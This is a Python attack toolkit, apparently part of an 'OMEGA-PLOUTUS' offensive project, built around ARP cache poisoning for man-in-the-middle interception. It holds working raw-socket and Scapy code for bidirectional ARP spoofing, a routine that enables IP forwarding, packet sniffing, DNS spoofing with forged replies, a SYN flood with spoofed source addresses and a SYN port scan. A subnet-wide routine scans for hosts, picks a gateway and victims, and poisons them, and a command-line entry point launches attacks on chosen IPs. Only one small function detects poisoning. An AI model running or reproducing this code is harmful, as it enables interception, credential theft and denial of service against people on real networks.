#!/usr/bin/env python3
"""
OMEGA-PLOUTUS ARP POISONING ATTACK IMPLEMENTATION
==================================================

Advanced ARP poisoning attacks integrated into OMEGA-PLOUTUS system.
Replaces APDU attacks with sophisticated network manipulation techniques.

Features:
- ARP cache poisoning for MITM attacks
- Gratuitous ARP for network disruption
- Advanced ARP spoofing techniques
- Integration with OMEGA AI decision engine

AUTHOR: OMEGA-PLOUTUS X Development Team
"""

import os
import sys
import time
import struct
import socket
import threading
from typing import Dict, List, Any, Optional, Tuple
import logging

# Import Scapy for advanced packet manipulation
try:
    import scapy.all as scapy
    from scapy.layers.l2 import ARP, Ether
    from scapy.layers.inet import IP, TCP, UDP, ICMP
    SCAPY_AVAILABLE = True
    logging.info("✅ Scapy library loaded successfully")
except ImportError:
    SCAPY_AVAILABLE = False
    logging.warning("⚠️ Scapy not available - falling back to raw sockets")
    scapy = None

# Configure logging
logging.basicConfig(
    level=logging.INFO,
    format='[OMEGA-ARP] %(asctime)s - %(levelname)s - %(message)s'
)

class OmegaARPAttack:
    """Advanced ARP Poisoning Attack Implementation"""

    def __init__(self):
        self.victim_ip = None
        self.victim_mac = None
        self.gateway_ip = None
        self.gateway_mac = None
        self.attacker_mac = None
        self.interface = None
        self.is_poisoning = False
        self.poison_thread = None
        self.arp_cache = {}

        # ARP packet constants
        self.ARP_ETHERTYPE = 0x0806
        self.ARP_REQUEST = 1
        self.ARP_REPLY = 2
        self.HARDWARE_TYPE = 1
        self.PROTOCOL_TYPE = 0x0800
        self.HARDWARE_SIZE = 6
        self.PROTOCOL_SIZE = 4

        logging.info("🔥 OMEGA ARP POISONING ATTACK INITIALIZED")

    def set_targets(self, victim_ip: str, gateway_ip: str, interface: str = "eth0"):
        """Set attack targets"""
        self.victim_ip = victim_ip
        self.gateway_ip = gateway_ip
        self.interface = interface

        # Get MAC addresses
        self.attacker_mac = self.get_interface_mac(interface)
        self.victim_mac = self.get_mac_address(victim_ip)
        self.gateway_mac = self.get_mac_address(gateway_ip)

        logging.info(f"🎯 Targets set - Victim: {victim_ip} ({self.victim_mac})")
        logging.info(f"🌐 Gateway: {gateway_ip} ({self.gateway_mac})")
        logging.info(f"🖥️  Interface: {interface} ({self.attacker_mac})")

    def start_arp_poisoning(self):
        """Start ARP poisoning attack"""
        if not all([self.victim_ip, self.gateway_ip, self.interface]):
            logging.error("❌ Targets not set - use set_targets() first")
            return False

        if self.is_poisoning:
            logging.warning("⚠️  ARP poisoning already running")
            return False

        logging.info("🕷️ Starting ARP poisoning attack...")

        # Start poisoning thread
        self.is_poisoning = True
        self.poison_thread = threading.Thread(target=self._arp_poison_loop, daemon=True)
        self.poison_thread.start()

        logging.info("✅ ARP poisoning attack started")
        return True

    def stop_arp_poisoning(self):
        """Stop ARP poisoning and restore ARP cache"""
        if not self.is_poisoning:
            return

        logging.info("🛑 Stopping ARP poisoning attack...")

        self.is_poisoning = False

        # Restore ARP cache
        self._restore_arp_cache()

        # Wait for thread to finish
        if self.poison_thread:
            self.poison_thread.join(timeout=5)

        logging.info("✅ ARP poisoning stopped and cache restored")

    def _arp_poison_loop(self):
        """Main ARP poisoning loop"""
        while self.is_poisoning:
            try:
                # Send ARP replies to victim (pretend to be gateway)
                self._send_arp_reply(self.victim_ip, self.victim_mac,
                                   self.gateway_ip, self.attacker_mac)

                # Send ARP replies to gateway (pretend to be victim)
                self._send_arp_reply(self.gateway_ip, self.gateway_mac,
                                   self.victim_ip, self.attacker_mac)

                time.sleep(2)  # Poison every 2 seconds

            except Exception as e:
                logging.error(f"ARP poisoning error: {e}")
                time.sleep(5)

    def _send_arp_reply(self, target_ip: str, target_mac: str,
                       spoofed_ip: str, spoofed_mac: str):
        """Send ARP reply packet"""
        try:
            # Create raw socket
            sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
            sock.bind((self.interface, 0))

            # Build ARP packet
            arp_packet = self._build_arp_packet(
                self.ARP_REPLY,
                spoofed_mac, spoofed_ip,
                target_mac, target_ip
            )

            # Build Ethernet frame
            eth_frame = self._build_ethernet_frame(target_mac, arp_packet)

            # Send packet
            sock.send(eth_frame)
            sock.close()

        except Exception as e:
            logging.error(f"Failed to send ARP reply: {e}")

    def _build_arp_packet(self, operation: int, sender_mac: str, sender_ip: str,
                         target_mac: str, target_ip: str) -> bytes:
        """Build ARP packet"""
        # Hardware type (Ethernet)
        packet = struct.pack('!H', self.HARDWARE_TYPE)

        # Protocol type (IPv4)
        packet += struct.pack('!H', self.PROTOCOL_TYPE)

        # Hardware size
        packet += struct.pack('!B', self.HARDWARE_SIZE)

        # Protocol size
        packet += struct.pack('!B', self.PROTOCOL_SIZE)

        # Operation
        packet += struct.pack('!H', operation)

        # Sender MAC
        packet += bytes.fromhex(sender_mac.replace(':', ''))

        # Sender IP
        packet += socket.inet_aton(sender_ip)

        # Target MAC
        packet += bytes.fromhex(target_mac.replace(':', ''))

        # Target IP
        packet += socket.inet_aton(target_ip)

        return packet

    def _build_ethernet_frame(self, dest_mac: str, arp_packet: bytes) -> bytes:
        """Build Ethernet frame containing ARP packet"""
        # Destination MAC
        frame = bytes.fromhex(dest_mac.replace(':', ''))

        # Source MAC (attacker)
        frame += bytes.fromhex(self.attacker_mac.replace(':', ''))

        # EtherType (ARP)
        frame += struct.pack('!H', self.ARP_ETHERTYPE)

        # ARP packet
        frame += arp_packet

        return frame

    def get_mac_address(self, ip: str) -> Optional[str]:
        """Get MAC address for IP address"""
        try:
            # Use ARP cache first
            with open('/proc/net/arp', 'r') as f:
                for line in f:
                    fields = line.split()
                    if len(fields) >= 4 and fields[0] == ip:
                        return fields[3]

            # Send ARP request
            sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
            sock.bind((self.interface, 0))

            # Build ARP request
            arp_request = self._build_arp_packet(
                self.ARP_REQUEST,
                self.attacker_mac, self.get_interface_ip(self.interface),
                'ff:ff:ff:ff:ff:ff', ip
            )

            eth_frame = self._build_ethernet_frame('ff:ff:ff:ff:ff:ff', arp_request)

            # Send request
            sock.send(eth_frame)

            # Listen for response (timeout after 1 second)
            sock.settimeout(1)
            try:
                response = sock.recv(4096)
                if len(response) >= 42:  # Ethernet + ARP
                    arp_data = response[14:42]  # ARP packet
                    sender_mac = ':'.join(f'{b:02x}' for b in arp_data[8:14])
                    return sender_mac
            except socket.timeout:
                pass
            finally:
                sock.close()

        except Exception as e:
            logging.error(f"Failed to get MAC address for {ip}: {e}")

        return None

    def get_interface_mac(self, interface: str) -> Optional[str]:
        """Get MAC address of network interface"""
        try:
            with open(f'/sys/class/net/{interface}/address', 'r') as f:
                return f.read().strip()
        except Exception as e:
            logging.error(f"Failed to get MAC for interface {interface}: {e}")
            return None

    def get_interface_ip(self, interface: str) -> Optional[str]:
        """Get IP address of network interface"""
        try:
            import subprocess
            result = subprocess.run(['ip', 'addr', 'show', interface],
                                  capture_output=True, text=True)
            for line in result.stdout.split('\n'):
                if 'inet ' in line:
                    ip = line.split()[1].split('/')[0]
                    return ip
        except Exception as e:
            logging.error(f"Failed to get IP for interface {interface}: {e}")
            return None

    def _restore_arp_cache(self):
        """Restore ARP cache to original state"""
        try:
            # Send correct ARP replies to restore cache
            if self.victim_mac and self.gateway_mac:
                # Tell victim the correct gateway MAC
                self._send_arp_reply(self.victim_ip, self.victim_mac,
                                   self.gateway_ip, self.gateway_mac)

                # Tell gateway the correct victim MAC
                self._send_arp_reply(self.gateway_ip, self.gateway_mac,
                                   self.victim_ip, self.victim_mac)

            logging.info("✅ ARP cache restored")

        except Exception as e:
            logging.error(f"Failed to restore ARP cache: {e}")

    def send_gratuitous_arp(self, ip: str, mac: str):
        """Send gratuitous ARP reply"""
        try:
            sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
            sock.bind((self.interface, 0))

            # Gratuitous ARP: sender and target IP are the same
            arp_packet = self._build_arp_packet(
                self.ARP_REPLY,
                mac, ip,
                'ff:ff:ff:ff:ff:ff', ip  # Broadcast target
            )

            eth_frame = self._build_ethernet_frame('ff:ff:ff:ff:ff:ff', arp_packet)
            sock.send(eth_frame)
            sock.close()

            logging.info(f"📡 Sent gratuitous ARP: {ip} -> {mac}")

        except Exception as e:
            logging.error(f"Failed to send gratuitous ARP: {e}")

    def arp_scan_network(self, network: str) -> Dict[str, str]:
        """Scan network for active hosts using ARP"""
        hosts = {}

        try:
            # Parse network (e.g., "192.168.1.0/24")
            network_parts = network.split('/')
            base_ip = network_parts[0]
            prefix = int(network_parts[1]) if len(network_parts) > 1 else 24

            # Calculate network range (simplified for /24)
            base_parts = base_ip.split('.')
            for i in range(1, 255):  # Skip .0 (network) and .255 (broadcast)
                target_ip = f"{base_parts[0]}.{base_parts[1]}.{base_parts[2]}.{i}"

                mac = self.get_mac_address(target_ip)
                if mac and mac != '00:00:00:00:00:00':
                    hosts[target_ip] = mac

            logging.info(f"🔍 ARP scan found {len(hosts)} active hosts")

        except Exception as e:
            logging.error(f"ARP scan failed: {e}")

        return hosts

    def execute_arp_spoofing_attack(self, victim_ip: str, target_ip: str) -> bool:
        """Execute ARP spoofing attack between two targets"""
        try:
            logging.info(f"🕷️ Executing ARP spoofing: {victim_ip} <-> {target_ip}")

            # Get MAC addresses
            victim_mac = self.get_mac_address(victim_ip)
            target_mac = self.get_mac_address(target_ip)

            if not victim_mac or not target_mac:
                logging.error("❌ Could not resolve MAC addresses")
                return False

            # Start spoofing threads
            spoof1 = threading.Thread(
                target=self._spoof_arp_continuous,
                args=(victim_ip, victim_mac, target_ip, self.attacker_mac),
                daemon=True
            )
            spoof2 = threading.Thread(
                target=self._spoof_arp_continuous,
                args=(target_ip, target_mac, victim_ip, self.attacker_mac),
                daemon=True
            )

            spoof1.start()
            spoof2.start()

            # Run for specified duration
            time.sleep(30)  # 30 seconds of spoofing

            logging.info("✅ ARP spoofing attack completed")
            return True

        except Exception as e:
            logging.error(f"ARP spoofing attack failed: {e}")
            return False

    def _spoof_arp_continuous(self, target_ip: str, target_mac: str,
                             spoof_ip: str, spoof_mac: str):
        """Continuously spoof ARP for a target"""
        while self.is_poisoning:
            try:
                self._send_arp_reply(target_ip, target_mac, spoof_ip, spoof_mac)
                time.sleep(2)
            except:
                break

    def detect_arp_poisoning(self) -> List[Dict[str, Any]]:
        """Detect ARP poisoning attempts"""
        anomalies = []

        try:
            # Read ARP cache
            with open('/proc/net/arp', 'r') as f:
                lines = f.readlines()[1:]  # Skip header

            ip_mac_map = {}
            for line in lines:
                fields = line.split()
                if len(fields) >= 4:
                    ip = fields[0]
                    mac = fields[3]
                    device = fields[5] if len(fields) > 5 else 'unknown'

                    if ip in ip_mac_map:
                        # Duplicate IP - possible poisoning
                        anomalies.append({
                            'type': 'duplicate_ip',
                            'ip': ip,
                            'mac1': ip_mac_map[ip],
                            'mac2': mac,
                            'device': device,
                            'severity': 'high'
                        })
                    else:
                        ip_mac_map[ip] = mac

            logging.info(f"🔍 ARP poisoning detection found {len(anomalies)} anomalies")

        except Exception as e:
            logging.error(f"ARP detection failed: {e}")

        return anomalies

    def execute_advanced_arp_attack(self, targets: List[str]) -> bool:
        """Execute advanced multi-target ARP attack"""
        try:
            logging.info(f"🕷️ Executing advanced ARP attack on {len(targets)} targets")

            # Get all MAC addresses
            target_info = {}
            for ip in targets:
                mac = self.get_mac_address(ip)
                if mac:
                    target_info[ip] = mac

            if len(target_info) < 2:
                logging.error("❌ Need at least 2 valid targets")
                return False

            # Start multi-target spoofing
            threads = []
            for i, (ip1, mac1) in enumerate(target_info.items()):
                for j, (ip2, mac2) in enumerate(target_info.items()):
                    if i != j:
                        thread = threading.Thread(
                            target=self._spoof_arp_continuous,
                            args=(ip1, mac1, ip2, self.attacker_mac),
                            daemon=True
                        )
                        threads.append(thread)
                        thread.start()

            # Let it run
            time.sleep(45)

            logging.info("✅ Advanced ARP attack completed")
            return True

        except Exception as e:
            logging.error(f"Advanced ARP attack failed: {e}")
            return False

    # ===========================================
    # SCAPY-ENHANCED METHODS
    # ===========================================

    def scapy_get_mac(self, ip: str) -> Optional[str]:
        """Get MAC address using Scapy (more reliable)"""
        if not SCAPY_AVAILABLE:
            return self.get_mac_address(ip)

        try:
            logging.info(f"🔍 Using Scapy to get MAC for {ip}")

            # Create ARP request
            arp_request = scapy.ARP(pdst=ip)
            broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
            arp_request_broadcast = broadcast / arp_request

            # Send and receive
            answered_list = scapy.srp(arp_request_broadcast, timeout=1, verbose=0)[0]

            if answered_list:
                return answered_list[0][1].hwsrc

        except Exception as e:
            logging.error(f"Scapy MAC resolution failed: {e}")

        return None

    def scapy_arp_poison(self, target_ip: str, spoof_ip: str) -> bool:
        """Perform ARP poisoning using Scapy"""
        if not SCAPY_AVAILABLE:
            logging.warning("⚠️ Scapy not available - using fallback method")
            return False

        try:
            logging.info(f"🕷️ Scapy ARP poison: {target_ip} -> {spoof_ip}")

            # Get target MAC
            target_mac = self.scapy_get_mac(target_ip)
            if not target_mac:
                logging.error(f"❌ Could not resolve MAC for {target_ip}")
                return False

            # Create ARP response packet
            arp_response = scapy.ARP(
                op=2,  # ARP reply
                pdst=target_ip,  # Target IP
                hwdst=target_mac,  # Target MAC
                psrc=spoof_ip,  # Spoofed source IP
                hwsrc=self.attacker_mac  # Attacker MAC
            )

            # Send the packet
            scapy.send(arp_response, verbose=0)
            logging.info(f"✅ Sent ARP poison: {target_ip} believes {spoof_ip} is at {self.attacker_mac}")
            return True

        except Exception as e:
            logging.error(f"Scapy ARP poison failed: {e}")
            return False

    def scapy_network_scan(self, network: str) -> Dict[str, str]:
        """Network scan using Scapy ARP requests"""
        if not SCAPY_AVAILABLE:
            return self.arp_scan_network(network)

        hosts = {}
        try:
            logging.info(f"🔍 Scapy network scan: {network}")

            # Create ARP request for entire subnet
            arp_request = scapy.ARP(pdst=network)
            broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
            arp_request_broadcast = broadcast / arp_request

            # Send and receive responses
            answered_list = scapy.srp(arp_request_broadcast, timeout=2, verbose=0)[0]

            # Process responses
            for sent, received in answered_list:
                hosts[received.psrc] = received.hwsrc

            logging.info(f"📊 Scapy found {len(hosts)} active hosts")

        except Exception as e:
            logging.error(f"Scapy network scan failed: {e}")

        return hosts

    def scapy_mitm_setup(self, victim_ip: str, gateway_ip: str) -> bool:
        """Set up Man-in-the-Middle using Scapy"""
        if not SCAPY_AVAILABLE:
            logging.warning("⚠️ Scapy not available for MITM")
            return False

        try:
            logging.info(f"🌐 Setting up MITM: {victim_ip} <-> {gateway_ip}")

            # Enable IP forwarding
            os.system("echo 1 > /proc/sys/net/ipv4/ip_forward")

            # Poison both directions
            victim_mac = self.scapy_get_mac(victim_ip)
            gateway_mac = self.scapy_get_mac(gateway_ip)

            if not victim_mac or not gateway_mac:
                logging.error("❌ Could not resolve MAC addresses")
                return False

            # Continuous poisoning in background
            def mitm_poison():
                while self.is_poisoning:
                    try:
                        # Poison victim (gateway MAC spoof)
                        scapy.send(scapy.ARP(op=2, pdst=victim_ip, hwdst=victim_mac,
                                           psrc=gateway_ip, hwsrc=self.attacker_mac), verbose=0)

                        # Poison gateway (victim MAC spoof)
                        scapy.send(scapy.ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac,
                                           psrc=victim_ip, hwsrc=self.attacker_mac), verbose=0)

                        time.sleep(2)
                    except:
                        break

            self.is_poisoning = True
            mitm_thread = threading.Thread(target=mitm_poison, daemon=True)
            mitm_thread.start()

            logging.info("✅ MITM setup complete - traffic interception active")
            return True

        except Exception as e:
            logging.error(f"MITM setup failed: {e}")
            return False

    def scapy_packet_sniff(self, interface: str = "eth0", filter_str: str = "", timeout: int = 30) -> List[Any]:
        """Packet sniffing using Scapy"""
        if not SCAPY_AVAILABLE:
            logging.warning("⚠️ Scapy not available for sniffing")
            return []

        packets = []
        try:
            logging.info(f"👂 Sniffing on {interface} for {timeout} seconds")

            def packet_handler(packet):
                packets.append(packet)

            # Start sniffing
            scapy.sniff(iface=interface, prn=packet_handler, filter=filter_str,
                       timeout=timeout, store=0)

            logging.info(f"📦 Captured {len(packets)} packets")

        except Exception as e:
            logging.error(f"Packet sniffing failed: {e}")

        return packets

    def scapy_dns_spoof(self, victim_ip: str, domain: str, fake_ip: str) -> bool:
        """DNS spoofing attack using Scapy"""
        if not SCAPY_AVAILABLE:
            logging.warning("⚠️ Scapy not available for DNS spoofing")
            return False

        try:
            logging.info(f"🕵️ DNS spoofing: {domain} -> {fake_ip} for {victim_ip}")

            def dns_spoof(packet):
                if (packet.haslayer(scapy.IP) and
                    packet.haslayer(scapy.UDP) and
                    packet.haslayer(scapy.DNS) and
                    packet[scapy.DNS].qr == 0 and  # DNS query
                    domain in str(packet[scapy.DNS].qd.qname)):

                    # Craft spoofed DNS response
                    ip = scapy.IP(src=packet[scapy.IP].dst, dst=packet[scapy.IP].src)
                    udp = scapy.UDP(sport=packet[scapy.UDP].dport, dport=packet[scapy.UDP].sport)
                    dns = scapy.DNS(
                        id=packet[scapy.DNS].id,
                        qr=1,  # Response
                        aa=1,  # Authoritative
                        qd=packet[scapy.DNS].qd,
                        an=scapy.DNSRR(rrname=domain, ttl=10, rdata=fake_ip)
                    )

                    spoofed_packet = ip / udp / dns
                    scapy.send(spoofed_packet, verbose=0)
                    logging.info(f"✅ Spoofed DNS: {domain} -> {fake_ip}")

            # Sniff for DNS queries and spoof responses
            scapy.sniff(iface=self.interface, prn=dns_spoof, filter="udp port 53", timeout=60, store=0)

            return True

        except Exception as e:
            logging.error(f"DNS spoofing failed: {e}")
            return False

    def scapy_syn_flood(self, target_ip: str, target_port: int = 80, count: int = 1000) -> bool:
        """SYN flood attack using Scapy"""
        if not SCAPY_AVAILABLE:
            logging.warning("⚠️ Scapy not available for SYN flood")
            return False

        try:
            logging.info(f"🌊 SYN flooding {target_ip}:{target_port} with {count} packets")

            # Generate random source IPs and ports
            for i in range(count):
                src_ip = f"192.168.{i//254}.{i%254}"
                src_port = 1024 + (i % 64512)

                # Craft SYN packet
                ip = scapy.IP(src=src_ip, dst=target_ip)
                tcp = scapy.TCP(sport=src_port, dport=target_port, flags="S")
                packet = ip / tcp

                # Send packet
                scapy.send(packet, verbose=0)

                if i % 100 == 0:
                    logging.info(f"📤 Sent {i+1}/{count} SYN packets")

            logging.info("✅ SYN flood completed")
            return True

        except Exception as e:
            logging.error(f"SYN flood failed: {e}")
            return False

    def scapy_port_scan(self, target_ip: str, ports: List[int] = None) -> Dict[int, str]:
        """Port scanning using Scapy"""
        if not SCAPY_AVAILABLE:
            logging.warning("⚠️ Scapy not available for port scanning")
            return {}

        if ports is None:
            ports = list(range(1, 1025))  # Top 1024 ports

        open_ports = {}
        try:
            logging.info(f"🔍 Scanning {len(ports)} ports on {target_ip}")

            for port in ports:
                # Craft SYN packet
                ip = scapy.IP(dst=target_ip)
                tcp = scapy.TCP(dport=port, flags="S")
                packet = ip / tcp

                # Send and wait for response
                response = scapy.sr1(packet, timeout=1, verbose=0)

                if response and response.haslayer(scapy.TCP):
                    if response[scapy.TCP].flags == 0x12:  # SYN-ACK
                        open_ports[port] = "open"
                        logging.info(f"✅ Port {port} is open")

                        # Send RST to close connection
                        rst_packet = ip / scapy.TCP(dport=port, flags="R")
                        scapy.send(rst_packet, verbose=0)
                    elif response[scapy.TCP].flags == 0x14:  # RST
                        pass  # Closed
                else:
                    open_ports[port] = "filtered"  # No response

            logging.info(f"📊 Found {len([p for p in open_ports.values() if p == 'open'])} open ports")

        except Exception as e:
            logging.error(f"Port scan failed: {e}")

        return open_ports

# OMEGA Integration Functions

def omega_arp_poisoning_attack(victim_ip: str, gateway_ip: str, interface: str = "eth0") -> bool:
    """OMEGA-integrated ARP poisoning attack"""
    try:
        arp_attack = OmegaARPAttack()
        arp_attack.set_targets(victim_ip, gateway_ip, interface)

        success = arp_attack.start_arp_poisoning()

        if success:
            # Let it run for a while
            time.sleep(60)  # 1 minute of poisoning
            arp_attack.stop_arp_poisoning()

        return success

    except Exception as e:
        logging.error(f"OMEGA ARP attack failed: {e}")
        return False

def omega_arp_network_attack(network: str, interface: str = "eth0") -> Dict[str, Any]:
    """OMEGA ARP network-wide attack"""
    try:
        arp_attack = OmegaARPAttack()
        arp_attack.interface = interface

        # Scan network
        hosts = arp_attack.arp_scan_network(network)

        if len(hosts) >= 3:  # Need at least gateway + 2 victims
            # Pick gateway (usually .1 or .254)
            gateway_candidates = [ip for ip in hosts.keys() if ip.endswith('.1') or ip.endswith('.254')]
            gateway_ip = gateway_candidates[0] if gateway_candidates else list(hosts.keys())[0]

            # Pick victims (all except gateway)
            victims = [ip for ip in hosts.keys() if ip != gateway_ip]

            logging.info(f"🎯 Gateway: {gateway_ip}, Victims: {victims}")

            # Execute attacks on first victim
            if victims:
                arp_attack.set_targets(victims[0], gateway_ip, interface)
                arp_attack.start_arp_poisoning()
                time.sleep(30)
                arp_attack.stop_arp_poisoning()

        return {
            "hosts_found": len(hosts),
            "hosts": hosts,
            "attack_executed": len(hosts) >= 3
        }

    except Exception as e:
        logging.error(f"OMEGA network ARP attack failed: {e}")
        return {"error": str(e)}

if __name__ == "__main__":
    # Example usage
    import argparse

    parser = argparse.ArgumentParser(description="OMEGA ARP Poisoning Attack")
    parser.add_argument("--victim", help="Victim IP address")
    parser.add_argument("--gateway", help="Gateway IP address")
    parser.add_argument("--network", help="Network to scan (e.g., 192.168.1.0/24)")
    parser.add_argument("--interface", default="eth0", help="Network interface")

    args = parser.parse_args()

    if args.network:
        # Network scan and attack
        print(f"🔍 Scanning network: {args.network}")
        result = omega_arp_network_attack(args.network, args.interface)
        print(f"📊 Found {result.get('hosts_found', 0)} hosts")

    elif args.victim and args.gateway:
        # Single target attack
        print(f"🕷️ Attacking {args.victim} via {args.gateway}")
        success = omega_arp_poisoning_attack(args.victim, args.gateway, args.interface)
        print(f"✅ Attack {'successful' if success else 'failed'}")

    else:
        print("❌ Usage: python3 arp_poisoning_implementation.py --victim <ip> --gateway <ip>")
        print("   Or:   python3 arp_poisoning_implementation.py --network <cidr>")
